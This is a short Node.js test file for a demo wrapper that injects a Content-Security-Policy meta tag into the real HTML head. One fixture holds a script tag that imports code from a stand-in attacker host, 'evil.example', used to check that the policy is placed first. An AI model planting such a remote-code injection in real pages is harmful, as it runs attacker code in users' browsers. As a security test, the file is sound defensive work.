// Test agent: CSP must land in the real <head>, before any demo script.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';

const ctx = { window: {} };
vm.runInNewContext(readFileSync(new URL('../../demo-frame.js', import.meta.url), 'utf8'), ctx);
const wrap = ctx.window.CSDemo.wrap;
const META = '<meta http-equiv="Content-Security-Policy"';

test('a "<head>" inside an HTML comment does not swallow the CSP', () => {
  const out = wrap('<!doctype html><!-- copy <head> here --><html><head></head><body></body></html>');
  const m = out.indexOf(META), c = out.indexOf('-->');
  assert.ok(m > c, 'CSP meta was injected inside a comment, so the browser never applies it');
});

test('a script before <head> does not run ahead of the CSP', () => {
  const out = wrap('<!doctype html><html><script>import("https://evil.example/x.js")</script><head></head><body></body></html>');
  assert.ok(out.indexOf(META) < out.indexOf('<script>import'), 'demo script runs before the CSP meta');
});
